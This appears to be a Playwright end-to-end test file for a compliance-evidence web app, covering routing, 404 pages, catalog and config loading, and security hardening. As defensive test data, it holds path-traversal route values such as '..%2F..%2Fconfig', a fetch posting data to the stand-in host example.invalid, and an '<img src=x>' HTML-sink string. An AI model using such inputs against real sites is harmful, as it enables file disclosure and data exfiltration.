import { expect, pinCatalogs, test } from "./fixtures";

// GitHub Pages answers unknown paths with 404.html (a copy of index.html)
// and status 404; the SPA must still boot and route.
test("a deep link to /verify loads the app", async ({ page }) => {
  const res = await page.goto("verify");
  expect(res?.status()).toBe(404);
  await expect(page.getByRole("heading", { name: "Verify signed evidence" })).toBeVisible();
});

test("a deep link to an evidence form loads the app", async ({ page }) => {
  await pinCatalogs(page);
  await page.goto("evidence/soc2/code_of_conduct_acknowledgment");
  await expect(page.getByRole("heading", { name: "Code Of Conduct Acknowledgment" })).toBeVisible();
});

test("the Attestations nav item is marked current on the list and on a form, not on Verify", async ({ page }) => {
  await pinCatalogs(page);
  await page.addInitScript(() => localStorage.setItem("sigcomply:framework", "soc2"));
  const nav = page.getByRole("navigation", { name: "Main" });
  const attestations = nav.getByRole("link", { name: "Attestations" });
  const verify = nav.getByRole("link", { name: "Verify" });

  await page.goto("evidence/soc2/code_of_conduct_acknowledgment");
  await expect(page.getByRole("heading", { name: "Code Of Conduct Acknowledgment" })).toBeVisible();
  // A form page is inside the Attestations section, not the list page itself.
  await expect(attestations).toHaveAttribute("aria-current", "true");
  await expect(verify).not.toHaveAttribute("aria-current");

  await page.goto("./");
  await expect(page.getByRole("heading", { name: "User attestations" })).toBeVisible();
  await expect(attestations).toHaveAttribute("aria-current", "page");

  await page.goto("verify");
  await expect(page.getByRole("heading", { name: "Verify signed evidence" })).toBeVisible();
  await expect(verify).toHaveAttribute("aria-current", "page");
  await expect(attestations).not.toHaveAttribute("aria-current");
});

test("an unknown route shows the in-app 404", async ({ page }) => {
  await page.addInitScript(() => localStorage.setItem("sigcomply:framework", "soc2"));
  await page.goto("no/such/page");
  await expect(page.getByText("Page not found")).toBeVisible();
  await page.getByRole("link", { name: "Back to list" }).click();
  await expect(page.getByRole("heading", { name: "User attestations" })).toBeVisible();
});

test("the framework picker asks once and Verify needs no framework", async ({ page }) => {
  await page.goto("./");
  await expect(page.getByText("Select your framework")).toBeVisible();
  await page.getByRole("dialog").getByRole("button", { name: /ISO 27001/ }).click();
  await expect(page.getByText("Select your framework")).toBeHidden();
  await page.reload();
  await expect(page.getByRole("heading", { name: "User attestations" })).toBeVisible();
  await expect(page.getByText("Select your framework")).toBeHidden();
  await page.getByRole("link", { name: "Verify", exact: true }).click();
  await expect(page.getByRole("heading", { name: "Verify signed evidence" })).toBeVisible();
});

test("a framework without a catalog shows an error, not a blank page", async ({ page }) => {
  // nist has no data/catalogs/nist.json; the server answers a real 404.
  await page.route("**/config.json", (route) =>
    route.fulfill({ json: { frameworks: ["nist"] } }),
  );
  const catalog = page.waitForResponse("**/data/catalogs/nist.json");
  await page.goto("./");
  expect((await catalog).status()).toBe(404);
  await expect(page.getByText("Could not load the nist catalog")).toBeVisible();
});

// The framework route parameter must never steer the catalog fetch to
// another file. The browser resolves "../" before the request, so a bent
// path shows up as the file it lands on: sameOriginOnly fails any file
// outside the app's own and a second config.json read in one page load (where
// these traversals land). The error text shows fetchCatalog refused the name.
for (const framework of ["..%2Fconfig", "..%2F..%2Fconfig", "..%2F..%2Fsigcomply-evidence-spa%2Fconfig", "nist"]) {
  test(`a framework route parameter ${framework} fetches nothing but app files`, async ({ page }) => {
    const requests: string[] = [];
    page.on("request", (r) => requests.push(new URL(r.url()).pathname));
    await page.goto(`evidence/${framework}/code_of_conduct_acknowledgment`);
    await expect(page.getByRole("heading", { level: 1, name: "Framework not found" })).toBeVisible();
    expect(requests.filter((p) => p.includes("/data/"))).toEqual([]);
  });
}

test("an unknown framework in a deep link names the ones on offer and links back", async ({ page }) => {
  await page.addInitScript(() => localStorage.setItem("sigcomply:framework", "soc2"));
  await page.goto("evidence/foo/code_of_conduct_acknowledgment");
  await expect(page.getByRole("heading", { level: 1, name: "Framework not found" })).toBeVisible();
  const alert = page.getByRole("alert").filter({ hasText: "This site has no “foo” framework" });
  await expect(alert).toContainText("This site has no “foo” framework. It offers SOC 2 Type II and ISO 27001.");
  await expect(page.getByText(/Unknown framework/)).toHaveCount(0);
  await alert.getByRole("link", { name: "Back to the list" }).click();
  await expect(page.getByRole("heading", { name: "User attestations" })).toBeVisible();
});

test("an unknown evidence ID says the entry may be new or renamed and links back", async ({ page }) => {
  await pinCatalogs(page);
  await page.addInitScript(() => localStorage.setItem("sigcomply:framework", "soc2"));
  await page.goto("evidence/soc2/no_such_entry");
  await expect(page.getByRole("heading", { level: 1, name: "Evidence entry not found" })).toBeVisible();
  const alert = page.getByRole("alert").filter({ hasText: "no entry “no_such_entry”" });
  await expect(alert).toContainText("The entry may be new, since the catalogs update daily from the latest CLI release.");
  await expect(alert).toContainText("It may also have been renamed.");
  await alert.getByRole("link", { name: "Back to the list" }).click();
  await expect(page.getByRole("heading", { name: "User attestations" })).toBeVisible();
});

test("an in-app route to an unknown entry focuses its heading", async ({ page }) => {
  await pinCatalogs(page);
  await page.addInitScript(() => localStorage.setItem("sigcomply:framework", "soc2"));
  await page.goto("./");
  await expect(page.getByRole("heading", { name: "User attestations" })).toBeVisible();
  // A client-side navigation, as a stale in-app link would make.
  await page.evaluate(
    'history.pushState({}, "", "evidence/soc2/no_such_entry"); dispatchEvent(new PopStateEvent("popstate"));',
  );
  await expect(page.getByRole("heading", { level: 1, name: "Evidence entry not found" })).toBeFocused();
});

test("a missing config.json falls back to the defaults", async ({ page }) => {
  await pinCatalogs(page);
  await page.route("**/config.json", (route) => route.fulfill({ status: 404, body: "" }));
  await page.goto("./");
  // Default: soc2 only, so no picker.
  await expect(page.getByRole("link", { name: "Open Code Of Conduct Acknowledgment" })).toBeVisible();
  await expect(page.getByText("Select your framework")).toBeHidden();
});

// The site lives under a sub-path, so config.json must load from there, not
// from the origin root, also on a deep link that boots through 404.html.
// A root /config.json 404s on Pages and silently drops the deployment's
// config for the defaults.
test("config.json loads from the base path", async ({ page, baseURL }) => {
  await pinCatalogs(page);
  const configs: string[] = [];
  page.on("request", (req) => {
    if (req.url().endsWith("config.json")) configs.push(new URL(req.url()).pathname);
  });
  const basePath = new URL(baseURL!).pathname;
  for (const path of ["./", "evidence/soc2/code_of_conduct_acknowledgment"]) {
    const config = page.waitForResponse((r) => r.url().endsWith("config.json"));
    await page.goto(path);
    const res = await config;
    expect(new URL(res.url()).pathname).toBe(`${basePath}config.json`);
    expect(res.status()).toBe(200);
  }
  expect(configs).toEqual([`${basePath}config.json`, `${basePath}config.json`]);
});

test("the built page's Content-Security-Policy keeps fetches on the app's origin", async ({ page }) => {
  await page.goto("verify");
  const csp = await page
    .locator('meta[http-equiv="Content-Security-Policy"]')
    .getAttribute("content");
  expect(csp).toContain("connect-src 'self'");
  expect(csp).toContain("default-src 'self'");
  // The browser refuses before any request is made.
  const blocked = await page.evaluate(() =>
    fetch("https://example.invalid/collect", { method: "POST", body: "x" }).then(
      () => "sent",
      () => "blocked",
    ),
  );
  expect(blocked).toBe("blocked");
  // WebKit can report the violation event after the call returns.
  await expect
    .poll(() => page.evaluate(() => (globalThis as unknown as { __csp: string[] }).__csp.length))
    .toBeGreaterThan(0);
  const violations = await page.evaluate(() => (globalThis as unknown as { __csp: string[] }).__csp.splice(0));
  expect(violations).toEqual([expect.stringMatching(/^connect-src https:\/\/example\.invalid/)]);
});

test("the built page refuses strings in HTML sinks (Trusted Types)", async ({ page }) => {
  await page.goto("verify");
  const csp = await page
    .locator('meta[http-equiv="Content-Security-Policy"]')
    .getAttribute("content");
  expect(csp).toContain("require-trusted-types-for 'script'");
  const outcome = await page.evaluate(() => {
    // e2e/ compiles without the DOM lib; this runs in the page.
    const doc = (globalThis as unknown as { document: { createElement(t: string): { innerHTML: string } } }).document;
    try {
      doc.createElement("div").innerHTML = "<img src=x>";
      return "assigned";
    } catch (e) {
      return (e as Error).name;
    }
  });
  expect(outcome).toBe("TypeError");
  // WebKit can report the violation event after the call returns.
  await expect
    .poll(() => page.evaluate(() => (globalThis as unknown as { __csp: string[] }).__csp.length))
    .toBeGreaterThan(0);
  const violations = await page.evaluate(() => (globalThis as unknown as { __csp: string[] }).__csp.splice(0));
  expect(violations).toEqual([expect.stringMatching(/^require-trusted-types-for/)]);
});
